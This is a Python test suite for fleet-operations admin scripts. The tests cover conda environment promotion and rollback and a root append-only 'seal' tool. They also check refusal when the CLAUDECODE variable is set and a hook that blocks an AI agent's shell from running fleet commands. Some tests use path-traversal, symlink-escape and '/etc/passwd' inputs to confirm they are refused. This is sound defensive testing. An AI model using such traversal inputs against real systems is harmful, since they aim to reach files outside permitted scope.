        result = self.run_script("fleet-env-promote", "eliot_x")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertEqual(self.marker("eliot_x"), "rebuilt")
        self.assertEqual(self.marker("eliot_x__prev"), "old")
        self.assertFalse(os.path.exists(os.path.join(self.envs, "eliot_x__rebuild")))
        self.assertIn("build --only eliot_x --keep", self.calls_text())
        self.assertEqual(self.last_status(), "ok")
        back = self.run_script("fleet-env-promote", "eliot_x", "--rollback")
        self.assertEqual(back.returncode, 0, back.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")
        self.assertEqual(self.marker("eliot_x__rolledback"), "rebuilt")
        self.assertFalse(os.path.exists(os.path.join(self.envs, "eliot_x__prev")))

    def test_review_focus_4_running_process_is_refused_and_named(self):
        proc = self.start_from(self.live)
        result = self.run_script("fleet-env-promote", "eliot_x")
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("PID %d" % proc.pid, result.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")
        self.assertNotIn("rebuild", self.calls_text(), "refused before the rehearsal")
        self.assertIn("PID %d" % proc.pid, self.last_status())
        self.assertTrue(self.last_status().startswith("refused:"))

    def test_rollback_also_refuses_while_a_process_runs(self):
        os.makedirs(os.path.join(self.envs, "eliot_x__prev", "bin"))
        proc = self.start_from(self.live)
        result = self.run_script("fleet-env-promote", "eliot_x", "--rollback")
        self.assertEqual(result.returncode, 2)
        self.assertIn("PID %d" % proc.pid, result.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")

    def test_a_process_in_the_prev_or_another_env_does_not_block(self):
        other = os.path.join(self.envs, "eliot_y")
        os.makedirs(os.path.join(other, "bin"))
        self.start_from(other)
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_x").returncode, 0)

    def test_rehearsal_not_green_is_refused_and_the_live_env_is_untouched(self):
        write(self.env["FAKE_REBUILD_RC"], "1")
        result = self.run_script("fleet-env-promote", "eliot_x")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("not green", result.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")
        self.assertNotIn("rename", self.calls_text())

    def test_rebuilt_env_must_be_python_3_10(self):
        write(self.env["FAKE_REBUILT_VERSION"], "Python 3.12.3\n")
        result = self.run_script("fleet-env-promote", "eliot_x")
        self.assertEqual(result.returncode, 2)
        self.assertIn("not Python 3.10", result.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")

    def test_editable_installs_the_rebuilt_env_lacks_are_refused_unless_allowed(self):
        write(os.path.join(self.live, "editables.json"), json.dumps([{"name": "price_pipeline"}]))
        result = self.run_script("fleet-env-promote", "eliot_x")
        self.assertEqual(result.returncode, 2)
        self.assertIn("price-pipeline", result.stderr)
        self.assertEqual(self.marker("eliot_x"), "old")
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_x", "--allow-missing-editables").returncode, 0)

    def test_bad_names_and_missing_prev(self):
        for name in ("price_pipeline", "eliot_x__prev", "ELIOT_x", "eliot_"):
            self.assertEqual(self.run_script("fleet-env-promote", name).returncode, 2, name)
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_x", "--rollback").returncode, 2)  # no __prev
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_nolive").returncode, 2)

    def test_a_second_promote_replaces_the_older_prev(self):
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_x").returncode, 0)
        self.assertEqual(self.run_script("fleet-env-promote", "eliot_x").returncode, 0)
        self.assertEqual(self.marker("eliot_x__prev"), "rebuilt")


# ---------------------------------------------------------------------------------------------- fleet-seal

class TestSeal(Sandbox):
    def setUp(self):
        super().setUp()
        self.fs = load("fleet-seal")
        self.data = os.path.join(self.home, "Documents", "Projects", "ELIOT", "data", "primary")
        os.makedirs(os.path.join(self.data, "graph"))
        write(os.path.join(self.data, "graph", "chain.log"), "x")
        write(os.path.join(self.tmp, "outside.txt"), "x")
        self.sealed = []
        import pwd
        self.user = pwd.getpwuid(os.getuid()).pw_name

    def stub_setter(self, fd):
        self.sealed.append(os.fstat(fd).st_ino)

    def main(self, *args, environ=None):
        env = {"SUDO_USER": self.user}
        env.update(environ or {})
        return self.fs.main(list(args), environ=env, geteuid=lambda: 0, home_of=lambda user: self.home,
                            setter=self.stub_setter, lister=lambda path: "----a--------- " + path)

    def refused(self, path, fragment=None):
        code = self.main(path)
        self.assertEqual(code, 2, path)
        self.assertEqual(self.sealed, [], "nothing may be changed on a refusal: " + path)
        self.assertTrue(open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read().splitlines()[-1].split("\t")[4].startswith("refused:"))

    def test_review_focus_1_symlink_is_refused(self):
        os.symlink(os.path.join(self.data, "graph", "chain.log"), os.path.join(self.data, "link.log"))
        self.refused(os.path.join(self.data, "link.log"))
        os.symlink(os.path.join(self.tmp, "outside.txt"), os.path.join(self.data, "out.log"))
        self.refused(os.path.join(self.data, "out.log"))

    def test_review_focus_1_a_symlinked_parent_is_refused(self):
        os.symlink(os.path.join(self.data, "graph"), os.path.join(self.data, "g2"))
        self.refused(os.path.join(self.data, "g2", "chain.log"))
        os.symlink(self.tmp, os.path.join(self.data, "up"))
        self.refused(os.path.join(self.data, "up", "outside.txt"))

    def test_review_focus_1_dotdot_is_refused(self):
        self.refused(os.path.join(self.data, "graph", "..", "graph", "chain.log"))
        self.refused(os.path.join(self.data, "..", "primary", "graph"))
        self.refused(os.path.join(self.data, os.pardir, os.pardir, os.path.relpath(self.tmp, self.home), "outside.txt"))

    def test_review_focus_1_outside_data_primary_is_refused(self):
        self.refused(os.path.join(self.tmp, "outside.txt"))
        self.refused("/etc/passwd")
        self.refused(self.data + "_sibling/x")
        self.refused(os.path.join(os.path.dirname(self.data), "other.txt"))
        self.refused(self.data)                                    # data/primary itself
        self.refused(os.path.join(self.data, "missing.log"))      # does not exist
        self.refused("")

    def test_options_and_extra_arguments_are_refused(self):
        for args in (["-a", "x"], ["--remove", os.path.join(self.data, "graph")], [], ["a", "b"]):
            self.assertEqual(self.main(*args), 2, args)
        self.assertEqual(self.sealed, [])

    def test_a_real_file_and_a_directory_are_sealed_and_listed(self):
        for target in (os.path.join(self.data, "graph", "chain.log"), os.path.join(self.data, "graph")):
            self.assertEqual(self.main(target), 0)
        self.assertEqual(self.sealed, [os.stat(os.path.join(self.data, "graph", "chain.log")).st_ino, os.stat(os.path.join(self.data, "graph")).st_ino])
        lines = open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read().splitlines()
        self.assertEqual([l.split("\t")[4] for l in lines], ["ok", "ok"])

    def test_refuses_unless_root_and_without_sudo_user(self):
        env = {"SUDO_USER": self.user}
        self.assertEqual(self.fs.main([self.data + "/graph"], environ=env, geteuid=lambda: 1000, home_of=lambda u: self.home,
                                      setter=self.stub_setter), 2)
        self.assertEqual(self.fs.main([self.data + "/graph"], environ={}, geteuid=lambda: 0, home_of=lambda u: self.home,
                                      setter=self.stub_setter), 2)
        self.assertEqual(self.sealed, [])

    def test_claudecode_set_is_refused_and_logged(self):
        self.assertEqual(self.main(os.path.join(self.data, "graph", "chain.log"), environ={"CLAUDECODE": "1"}), 2)
        self.assertEqual(self.sealed, [])
        self.assertIn("CLAUDECODE", open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read())

    def test_source_has_no_path_that_clears_the_flag(self):
        source = open(os.path.join(WORK, "fleet-seal")).read()
        code = re.sub(r'""".*?"""', "", source, flags=re.S)
        code = "\n".join(line.split("#")[0] for line in code.splitlines())
        self.assertNotRegex(code, r"chattr")                       # no external chattr is called at all
        self.assertNotRegex(code, r"""['"][-+]a['"]""")
        self.assertNotRegex(code, r"&\s*~|\^\s*FS_APPEND|&=\s*~")  # no bit is ever cleared
        self.assertEqual(len(re.findall(r"FS_IOC_SETFLAGS", code)), 2)     # its definition and its one use
        self.assertRegex(code, r"buffer\[0\] = buffer\[0\] \| FS_APPEND_FL")
        self.assertEqual(self.fs.FS_APPEND_FL, 0x20)
        self.assertTrue(source.startswith("#!/usr/bin/python3 -I\n"))
        self.assertNotIn("import fleetlib", source)                # root code imports nothing from the repo

    def test_getflags_constant_against_a_real_file(self):
        """Read-only: FS_IOC_GETFLAGS is what chattr's lsattr uses; the constant must work on a real filesystem."""
        import array, fcntl
        path = os.path.join(self.tmp, "probe")
        write(path, "x")
        fd = os.open(path, os.O_RDONLY)
        try:
            buf = array.array("i", [0])
            try:
                fcntl.ioctl(fd, self.fs.FS_IOC_GETFLAGS, buf, True)
            except OSError as error:
                if error.errno in (errno.ENOTTY, errno.EOPNOTSUPP, errno.ENOSYS):
                    self.skipTest("this temp filesystem has no attribute flags")
                raise
            self.assertEqual(buf[0] & self.fs.FS_APPEND_FL, 0)
        finally:
            os.close(fd)

    def test_log_line_has_the_same_shape_as_the_other_scripts(self):
        import fleetlib
        mine = self.fs.log_line(["/x"], "refused: why").rstrip("\n").split("\t")
        theirs = fleetlib.log_line("fleet-seal", ["/x"], None, "refused: why").rstrip("\n").split("\t")
        self.assertEqual(len(mine), 5)
        self.assertEqual(mine[1:], theirs[1:])


# ---------------------------------------------------------------------------------------------- shared rules

SCRIPTS = {
    "fleet-apply": ["pipelines/pipe_a"],
    "fleet-repo-new": ["daemons", "zzz"],
    "fleet-env-promote": ["eliot_x"],
    "fleet-seal": ["/nonexistent"],
}


class TestClaudeCode(Sandbox):
    def test_every_script_refuses_with_claudecode_set_and_changes_nothing(self):
        write(self.crontab, "# untouched\n")
        os.makedirs(os.path.join(self.conda_base, "envs", "eliot_x", "bin"))
        for name, args in SCRIPTS.items():
            before = (open(self.crontab).read(), sorted(os.listdir(os.path.join(self.root, "daemons"))),
                      sorted(os.listdir(os.path.join(self.conda_base, "envs"))))
            result = self.run_script(name, *args, env_extra={"CLAUDECODE": "1"})
            self.assertEqual(result.returncode, 2, (name, result.stderr))
            self.assertIn("CLAUDECODE", result.stderr)
            after = (open(self.crontab).read(), sorted(os.listdir(os.path.join(self.root, "daemons"))),
                     sorted(os.listdir(os.path.join(self.conda_base, "envs"))))
            self.assertEqual(before, after, name)
            self.assertEqual(self.calls_text(), "", name)
        refused = [line for line in self.log_lines() if line[4].startswith("refused: CLAUDECODE")]
        self.assertEqual([line[1] for line in refused], ["fleet-apply", "fleet-repo-new", "fleet-env-promote"])  # seal has no user to log under


class TestRunLog(Sandbox):
    LINE = re.compile(r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")

    def test_every_refusal_and_every_success_writes_one_line(self):
        self.save_registry()
        self.assertEqual(self.run_script("fleet-repo-new", "daemons", "ok_one").returncode, 0)
        self.assertEqual(self.run_script("fleet-repo-new", "daemons", "Bad").returncode, 2)
        self.assertEqual(self.run_script("fleet-apply", "nope").returncode, 2)
        self.assertEqual(self.run_script("fleet-env-promote", "bad").returncode, 2)
        self.assertEqual(self.run_script("fleet-repo-new", "daemons", "x", env_extra={"CLAUDECODE": "1"}).returncode, 2)
        lines = self.log_lines()
        self.assertEqual([line[1] for line in lines], ["fleet-repo-new", "fleet-repo-new", "fleet-apply", "fleet-env-promote", "fleet-repo-new"])
        self.assertEqual(lines[0][4], "ok")
        for line in lines[1:]:
            self.assertTrue(line[4].startswith("refused: "), line)
        for line in lines:
            self.assertEqual(len(line), 5)
            self.assertRegex(line[0], self.LINE)
            self.assertIsInstance(json.loads(line[2]), list)
        self.assertEqual(json.loads(lines[0][2]), ["daemons", "ok_one"])
        self.assertEqual(lines[0][3], "-")
        self.assertNotIn("\r", open(self.log).read())

    def test_usage_error_is_a_logged_refusal_and_help_logs_nothing(self):
        self.save_registry()
        self.assertEqual(self.run_script("fleet-apply").returncode, 2)
        self.assertTrue(self.last_status().startswith("refused: usage"))
        count = len(self.log_lines())
        self.assertEqual(self.run_script("fleet-apply", "--help").returncode, 0)
        self.assertEqual(len(self.log_lines()), count)

    def test_an_unwritable_log_stops_the_work(self):
        self.save_registry()
        os.makedirs(os.path.dirname(self.log))
        os.makedirs(self.log)  # the log path is a directory: it cannot be appended to
        result = self.run_script("fleet-repo-new", "daemons", "never")
        self.assertEqual(result.returncode, 1)
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "never")))


# ---------------------------------------------------------------------------------------------- registry, settings, files

class TestShippedFiles(unittest.TestCase):
    def test_registry_canonical_hash_is_the_weather_pipeline_copy(self):
        registry = json.load(slurp_file(os.path.join(WORK, "registry.json")))
        path = os.path.join(REAL_ROOT, registry["crontab_installer"]["canonical_repo"], "tools", "install_crontab.py")
        if not os.path.exists(path):
            self.skipTest("not on this machine")
        self.assertEqual(sha(path), registry["crontab_installer"]["sha256"])

    def test_registry_shape(self):
        registry = json.load(slurp_file(os.path.join(WORK, "registry.json")))
        self.assertEqual(registry["trades"], ["daemons", "pipelines", "parsers"])
        for key, entry in registry["repos"].items():
            self.assertFalse(key.startswith("/"), key)
            for step in entry.get("steps", [entry]):
                self.assertTrue(step["kind"] == "crontab" or step["kind"].startswith("unit:"), key)
        self.assertNotIn("/home/", slurp(os.path.join(WORK, "registry.json")))

    def test_no_absolute_home_path_crlf_or_secret_in_any_shipped_file(self):
        for directory, _, files in os.walk(WORK):
            if "__pycache__" in directory:
                continue
            for name in files:
                if name.endswith(".pyc"):
                    continue
                data = slurp(os.path.join(directory, name), "rb")
                self.assertNotIn(b"\r", data, name)
                if name != "test_fleet_ops.py":
                    self.assertNotIn(b"/home/", data, name)

    def test_scripts_are_executable_and_use_the_system_python(self):
        for name in SCRIPTS:
            path = os.path.join(WORK, name)
            self.assertTrue(os.stat(path).st_mode & stat.S_IXUSR, name)
            self.assertTrue(slurp(path).splitlines()[0].startswith("#!/usr/bin/python3"), name)


class TestManagedSettings(unittest.TestCase):
    def setUp(self):
        self.settings = json.load(slurp_file(os.path.join(WORK, "managed-settings.json")))
        self.hooks = self.settings["hooks"]["PreToolUse"]

    def test_carries_the_wo60_fence_hook_unchanged(self):
        path = os.path.join(WORK, "..", "managed-fence", "managed-settings.json")
        wo60 = json.load(slurp_file(path))
        self.assertEqual(self.hooks[0], wo60["hooks"]["PreToolUse"][0])
        self.assertEqual(set(self.settings), {"permissions", "hooks"})
        self.assertEqual(set(self.settings["hooks"]), {"PreToolUse"})

    def run_hook(self, payload, raw=None):
        command = self.hooks[1]["hooks"][0]["command"]
        return subprocess.run(["sh", "-c", command], input=raw if raw is not None else json.dumps(payload), capture_output=True, text=True)

    def bash(self, command):
        return self.run_hook({"tool_name": "Bash", "tool_input": {"command": command}})

    def test_matcher_and_deny_list(self):
        self.assertEqual(self.hooks[1]["matcher"], "Bash")
        deny = self.settings["permissions"]["deny"]
        for name in ("fleet-apply", "fleet-repo-new", "fleet-env-promote", "fleet-seal"):
            self.assertIn("Bash(%s:*)" % name, deny)
            self.assertIn("Bash(%s)" % name, deny)

    def test_refuses_every_way_of_naming_a_fleet_command(self):
        for command in ("fleet-apply trunk", "fleet-repo-new daemons x", "fleet-env-promote eliot_x --rollback",
                        "sudo fleet-seal /x", "sudo /usr/local/sbin/fleet-seal /x", "cd /tmp && fleet-apply graph",
                        "~/.local/bin/fleet-apply graph", "bash -c 'fleet-apply graph'", "echo y | fleet-apply graph --yes",
                        "FOO=1 fleet-seal x", "python3 /w/fleet-ops/fleet-apply graph", "fleet-apply"):
            result = self.bash(command)
            self.assertEqual(result.returncode, 2, command)
            self.assertIn("REFUSED", result.stderr)

    def test_lets_ordinary_commands_through(self):
        for command in ("ls", "git add work/fleet-ops", "python3 work/fleet-ops/tests/test_fleet_ops.py", "git commit -m 'fleet-ops scripts'",
                        "cat registry.json", "echo fleet-sealed fleet-applying"):
            self.assertEqual(self.bash(command).returncode, 0, command)
        self.assertEqual(self.run_hook({"tool_name": "Read", "tool_input": {"file_path": "/x/fleet-apply"}}).returncode, 0)

    def test_fails_closed_on_a_payload_it_cannot_read(self):
        self.assertEqual(self.run_hook(None, raw="not json").returncode, 2)


if __name__ == "__main__":
    unittest.main(verbosity=1, warnings="ignore")
